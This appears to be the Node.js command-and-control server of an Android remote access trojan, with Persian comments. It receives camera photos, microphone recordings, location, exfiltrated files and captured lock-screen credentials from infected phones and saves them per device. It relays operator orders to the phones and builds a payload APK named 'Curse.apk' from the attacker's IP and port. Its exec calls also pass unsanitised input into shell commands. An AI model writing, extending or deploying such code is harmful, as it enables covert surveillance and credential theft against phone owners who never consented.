const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const path = require('path');
const { exec } = require('child_process');
const fs = require('fs');
const os = require('os');

const app = express();
const server = http.createServer(app);

// Socket.IO با تنظیمات سازگار با کلاینت اندروید (allowEIO3)
const io = new Server(server, {
    cors: {
        origin: "*",
        methods: ["GET", "POST"]
    },
    allowEIO3: true, // برای سازگاری با socket.io-client 2.x
    pingInterval: 10000,
    pingTimeout: 30000
});

// Global Logger
function sysLog(msg, type = 'info') {
    const time = new Date().toLocaleTimeString();
    const entry = { time, msg, type };
    io.emit('sys_log', entry);
    console.log(`[${time}] ${msg}`);
}

app.use(express.static(path.join(__dirname, 'public')));
app.use('/output', express.static(path.join(__dirname, 'output')));
app.use('/Downloads', express.static(path.join(__dirname, 'Downloads')));
app.use(express.json());

let clients = {}; // socket.id -> { details }
let activeRecordings = {};

// Stats tracking
let stats = {
    sent: { bytes: 0, packets: 0, lastBytes: 0, rate: 0 },
    recv: { bytes: 0, packets: 0, lastBytes: 0, rate: 0 }
};

['output', 'Downloads'].forEach(dir => {
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
});

function saveMedia(clientId, type, base64Data, ext) {
    try {
        const buffer = Buffer.from(base64Data, 'base64');
        const filename = `${Date.now()}.${ext}`;
        const filepath = path.join(__dirname, 'Downloads', clientId, type, filename);
        fs.writeFileSync(filepath, buffer);
    } catch (e) { console.error('saveMedia error', e); }
}

function saveFile(clientId, fileName, base64Data) {
    try {
        const buffer = Buffer.from(base64Data, 'base64');
        const filepath = path.join(__dirname, 'Downloads', clientId, 'files', fileName);
        fs.writeFileSync(filepath, buffer);
    } catch (e) { console.error('saveFile error', e); }
}

function saveLockData(clientId, data) {
    try {
        const filepath = path.join(__dirname, 'Downloads', clientId, 'lock_credentials.json');
        let existing = [];
        if (fs.existsSync(filepath)) {
            existing = JSON.parse(fs.readFileSync(filepath));
        }
        data.server_time = new Date().toLocaleString();
        existing.push(data);
        fs.writeFileSync(filepath, JSON.stringify(existing, null, 2));
    } catch (e) { console.error('saveLockData error', e); }
}

// Stats and System Info Loop
setInterval(() => {
    stats.sent.rate = stats.sent.bytes - stats.sent.lastBytes;
    stats.recv.rate = stats.recv.bytes - stats.recv.lastBytes;
    stats.sent.lastBytes = stats.sent.bytes;
    stats.recv.lastBytes = stats.recv.bytes;

    const sysInfo = {
        cpu: (os.loadavg()[0] * 10).toFixed(1) + '%',
        ram: ((1 - os.freemem() / os.totalmem()) * 100).toFixed(1) + '%',
        uptime: Math.floor(os.uptime() / 3600) + 'h ' + Math.floor((os.uptime() % 3600) / 60) + 'm',
        platform: os.platform() + ' ' + os.release()
    };

    io.emit('stats_update', { stats, sysInfo });
}, 2000);

// ========== Socket.IO Logic ==========
io.on('connection', (socket) => {
    console.log('New connection:', socket.id);
    sysLog(`NEW_CONNECTION: ${socket.id}`);

    // برای داشبورد وب: ارسال لیست کلاینت‌های فعال
    const activeClients = Object.keys(clients).map(id => ({ id, details: clients[id].details }));
    socket.emit('initial_clients', activeClients);

    // پیام از سمت کلاینت اندروید (type: login, camera, location, ...)
    socket.on('message', (data) => {
        try {
            const json = JSON.parse(data);
            stats.recv.bytes += data.length;
            stats.recv.packets += 1;

            if (json.type === 'login') {
                const clientId = `${json.model}_${socket.id}`;
                let country = 'Unknown';
                const countryPath = path.join(__dirname, 'Downloads', clientId, 'country.txt');
                if (fs.existsSync(countryPath)) {
                    country = fs.readFileSync(countryPath, 'utf8').trim();
                }
                json.country = country;

                clients[socket.id] = { socket, details: json, clientId };
                io.emit('client_connected', { id: socket.id, details: json });
                sysLog(`CLIENT_CONNECTED: ${json.model} (${socket.id})`, 'ok');

                // ساخت پوشه‌های لازم
                const deviceDir = path.join(__dirname, 'Downloads', clientId);
                ['camera', 'mic', 'files'].forEach(sub => {
                    const subDir = path.join(deviceDir, sub);
                    if (!fs.existsSync(subDir)) fs.mkdirSync(subDir, { recursive: true });
                });
            } else {
                // سایر پیام‌ها (camera, location, mic, ...)
                const clientId = clients[socket.id] ? clients[socket.id].clientId : socket.id;
                if (json.type === 'camera') {
                    saveMedia(clientId, 'camera', json.image, 'jpg');
                } else if (json.type === 'location') {
                    if (json.country) {
                        const countryPath = path.join(__dirname, 'Downloads', clientId, 'country.txt');
                        fs.writeFileSync(countryPath, json.country);
                        if (clients[socket.id]) clients[socket.id].details.country = json.country;
                    }
                } else if (json.type === 'mic') {
                    saveMedia(clientId, 'mic', json.audio, 'aac');
                } else if (json.type === 'mic_chunk') {
                    if (activeRecordings[clientId]) {
                        const audioBuffer = Buffer.from(json.data, 'base64');
                        activeRecordings[clientId].stream.write(audioBuffer);
                    }
                } else if (json.type === 'file_download') {
                    saveFile(clientId, json.name, json.data);
                } else if (json.type === 'lock_captured') {
                    saveLockData(clientId, json);
                }
                io.emit('client_data', { id: socket.id, data: json });
            }
        } catch (e) {
            console.error('Message parse error:', e);
        }
    });

    // برای داشبورد وب: ارسال دستور به کلاینت
    socket.on('order', (data) => {
        const { id, order, params } = data;
        const target = clients[id];
        if (target && target.socket) {
            try {
                // منطق ضبط صدا (مشابه قبل)
                if (order === 'mic') {
                    const clientId = target.clientId;
                    if (params.action === 'start' && params.mode === 'record') {
                        const sampleRate = params.sample_rate || 11025;
                        const timestamp = Date.now();
                        const filename = `recording_${timestamp}.pcm`;
                        const filepath = path.join(__dirname, 'Downloads', clientId, 'mic', filename);
                        activeRecordings[clientId] = {
                            filepath, sampleRate, timestamp,
                            stream: fs.createWriteStream(filepath)
                        };
                    } else if (params.action === 'stop') {
                        if (activeRecordings[clientId]) {
                            const rec = activeRecordings[clientId];
                            rec.stream.end();
                            const mp3Path = rec.filepath.replace('.pcm', '.mp3');
                            const ffmpegCmd = `ffmpeg -f s16le -ar ${rec.sampleRate} -ac 1 -i "${rec.filepath}" "${mp3Path}"`;
                            exec(ffmpegCmd, (err) => {
                                if (!err) {
                                    fs.unlinkSync(rec.filepath);
                                    io.emit('client_data', {
                                        id: id,
                                        data: { type: 'mic_saved', file: `/Downloads/${clientId}/mic/recording_${rec.timestamp}.mp3` }
                                    });
                                }
                            });
                            delete activeRecordings[clientId];
                        }
                    }
                }
                const msg = JSON.stringify({ order, ...params });
                target.socket.emit('message', msg);

                stats.sent.bytes += msg.length;
                stats.sent.packets += 1;
            } catch (e) { console.error('Order send error:', e); }
        }
    });

    // Build APK (همان منطق قبلی)
    socket.on('build_apk', (config) => {
        sysLog(`BUILD_STARTED: ${config.ip}:${config.port}`);
        exec(`node builder.js ${config.ip} ${config.port}`, (err, stdout, stderr) => {
            io.emit('build_log', stdout + stderr);
            if (!err) {
                io.emit('build_success', 'Curse.apk');
                sysLog(`BUILD_SUCCESS: Curse.apk`, 'ok');
            } else {
                sysLog(`BUILD_FAILED`, 'err');
            }
        });
    });

    socket.on('build_apk_advanced', (config) => {
        sysLog(`ADVANCED_BUILD_STARTED: ${config.appName}`);
        const configPath = path.join(__dirname, 'build_config.json');
        fs.writeFileSync(configPath, JSON.stringify(config));
        exec(`node builder.js --config build_config.json`, (err, stdout, stderr) => {
            io.emit('build_log', stdout + stderr);
            if (!err) {
                io.emit('build_success', 'Curse.apk');
                sysLog(`ADVANCED_BUILD_SUCCESS: ${config.appName}`, 'ok');
            } else {
                sysLog(`ADVANCED_BUILD_FAILED`, 'err');
            }
        });
    });

    socket.on('disconnect', () => {
        if (clients[socket.id]) {
            const clientId = clients[socket.id].clientId;
            if (activeRecordings[clientId]) {
                const rec = activeRecordings[clientId];
                rec.stream.end();
                const mp3Path = rec.filepath.replace('.pcm', '.mp3');
                exec(`ffmpeg -f s16le -ar ${rec.sampleRate} -ac 1 -i "${rec.filepath}" "${mp3Path}"`, (err) => {
                    if (!err) fs.unlinkSync(rec.filepath);
                });
                delete activeRecordings[clientId];
            }
            delete clients[socket.id];
            io.emit('client_disconnected', socket.id);
            sysLog(`CLIENT_DISCONNECTED: ${socket.id}`, 'err');
        }
    });
});

// ========== شروع سرور ==========
const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running on port ${PORT}`);
});